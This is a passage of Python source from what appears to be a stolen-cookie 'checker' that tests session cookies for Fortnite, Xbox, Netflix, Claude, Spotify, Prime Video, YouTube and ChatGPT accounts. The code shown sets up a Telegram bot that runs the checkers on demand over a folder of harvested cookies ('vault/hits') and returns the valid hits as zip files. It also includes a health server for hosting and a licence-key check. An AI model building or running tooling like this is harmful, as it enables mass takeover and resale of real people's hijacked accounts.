    return _run_threaded_service("chatgpt", "ChatGPT", cookie_source, config, _chk, _generic_cookie_hit_entry("ChatGPT"))


CHECKER_DISPATCH = {
    "1": ("Fortnite", run_fortnite_cli_checker),
    "2": ("Xbox", run_xbox_cli_checker),
    "3": ("Netflix", run_netflix_cli_checker),
    "4": ("Claude", run_claude_cli_checker),
    "5": ("Spotify", run_spotify_cli_checker),
    "6": ("Prime Video", run_prime_cli_checker),
    "7": ("YouTube", run_youtube_cli_checker),
    "8": ("ChatGPT", run_chatgpt_cli_checker),
    "fortnite": ("Fortnite", run_fortnite_cli_checker),
    "xbox": ("Xbox", run_xbox_cli_checker),
    "netflix": ("Netflix", run_netflix_cli_checker),
    "claude": ("Claude", run_claude_cli_checker),
    "spotify": ("Spotify", run_spotify_cli_checker),
    "prime": ("Prime Video", run_prime_cli_checker),
    "youtube": ("YouTube", run_youtube_cli_checker),
    "chatgpt": ("ChatGPT", run_chatgpt_cli_checker),
}


def _handle_telegram_command(text: str, chat_id: str, token: str, cfg: dict) -> None:
    global _ACTIVE_JOB
    cmd = text.strip().split()[0].lower().lstrip("/")
    if "@" in cmd:
        cmd = cmd.split("@", 1)[0]

    if cmd == "start":
        _tg_call(
            token,
            "sendMessage",
            {
                "chat_id": chat_id,
                "text": "⚡ Fast 1 CPU / 2 GB RAM Singapore bot ready. Commands: /fortnite, /xbox, /netflix, /claude, /spotify, /prime, /youtube, /chatgpt, /status",
            },
        )
        return

    if cmd == "status":
        t0 = time.monotonic()
        _tg_call(token, "getMe", timeout=5)
        ping_ms = int((time.monotonic() - t0) * 1000)
        with _JOB_LOCK:
            busy = _ACTIVE_JOB or "idle"
        _tg_call(
            token,
            "sendMessage",
            {
                "chat_id": chat_id,
                "text": f"Region: {os.environ.get('RENDER_REGION', 'singapore')} | Plan: 1 CPU / 2 GB RAM | Job: {busy} | TG RTT: {ping_ms}ms",
            },
        )
        return

    if cmd in CHECKER_DISPATCH:
        label, runner = CHECKER_DISPATCH[cmd]
        source_dir = os.environ.get("COOKIE_SOURCE", "/var/data/vault/hits")
        with _JOB_LOCK:
            if _ACTIVE_JOB is not None:
                _tg_call(token, "sendMessage", {"chat_id": chat_id, "text": f"⏳ Already running {_ACTIVE_JOB}. Wait for it to finish."})
                return
            _ACTIVE_JOB = label

        _tg_call(token, "sendMessage", {"chat_id": chat_id, "text": f"▶ Running {label} on {source_dir}..."})

        def _job():
            global _ACTIVE_JOB
            try:
                fast_cfg = dict(cfg)
                fast_cfg["threads"] = min(int(cfg.get("threads", 32)), 48)
                zip_out = runner(source_dir, fast_cfg)
                msg = f"✅ {label} done -> {zip_out.name}" if zip_out else f"ℹ️ {label} done — 0 hits."
                _tg_call(token, "sendMessage", {"chat_id": chat_id, "text": msg})
            finally:
                with _JOB_LOCK:
                    _ACTIVE_JOB = None

        threading.Thread(target=_job, daemon=True).start()


def poll_telegram_commands(cfg: dict, stop_event: threading.Event) -> None:
    """Long-poll Telegram updates cleanly with conflict backoff."""
    token, allowed_chat = _resolve_tg_credentials(cfg)
    if not token:
        return

    _tg_call(token, "deleteWebhook", {"drop_pending_updates": False}, timeout=8)
    offset = 0
    conflict_backoff = 3.0

    while not stop_event.is_set():
        data = _tg_call(
            token,
            "getUpdates",
            {"offset": offset, "timeout": 25, "allowed_updates": ["message"]},
            timeout=35,
        )
        if isinstance(data, dict) and data.get("conflict"):
            time.sleep(conflict_backoff)
            conflict_backoff = min(conflict_backoff * 1.5, 20.0)
            continue
        conflict_backoff = 3.0

        updates = data.get("result") if isinstance(data, dict) else None
        if not isinstance(updates, list):
            time.sleep(1.0)
            continue

        for upd in updates:
            upd_id = upd.get("update_id")
            if isinstance(upd_id, int):
                offset = upd_id + 1
            msg = upd.get("message") or {}
            chat_id = str((msg.get("chat") or {}).get("id", ""))
            text = str(msg.get("text") or "")
            if not text.startswith("/"):
                continue
            if allowed_chat and chat_id != str(allowed_chat):
                continue
            threading.Thread(
                target=_handle_telegram_command,
                args=(text, chat_id, token, cfg),
                daemon=True,
            ).start()


def _start_render_health_server() -> None:
    port = int(os.environ.get("PORT", "10000"))
    region = os.environ.get("RENDER_REGION", "singapore")
    plan = os.environ.get("RENDER_COMPUTE_PLAN", "1c-2g")

    class HealthHandler(BaseHTTPRequestHandler):
        def do_GET(self):
            with _JOB_LOCK:
                active = _ACTIVE_JOB
            body = json.dumps({
                "status": "ok",
                "region": region,
                "plan": plan,
                "active_job": active,
                "services": 8,
                "output": "zip_only",
            }).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format, *args):
            return

    server = ThreadingHTTPServer(("0.0.0.0", port), HealthHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()


def main() -> None:
    _enable_vt_mode()
    _start_render_health_server()
    cfg = load_config()
    stop_event = threading.Event()

    threading.Thread(target=setup_telegram_bot_commands_and_welcome, args=(cfg,), daemon=True).start()
    threading.Thread(target=poll_telegram_commands, args=(cfg, stop_event), daemon=True).start()

    region = os.environ.get("RENDER_REGION", "singapore")
    print(f"[Render] Region={region} Plan=1c-2g Services=8 Output=ZIP-ONLY", flush=True)

    saved_key = str(cfg.get("saved_key", "")).strip()
    if saved_key:
        ok, days, msg = verify_key_with_github(saved_key, already_saved=True)
        print(f"[Auth] {msg} ({days}d)" if ok else f"[Auth] {msg}", flush=True)

    try:
        while True:
            time.sleep(60)
    except KeyboardInterrupt:
        stop_event.set()


if __name__ == "__main__":
    main()
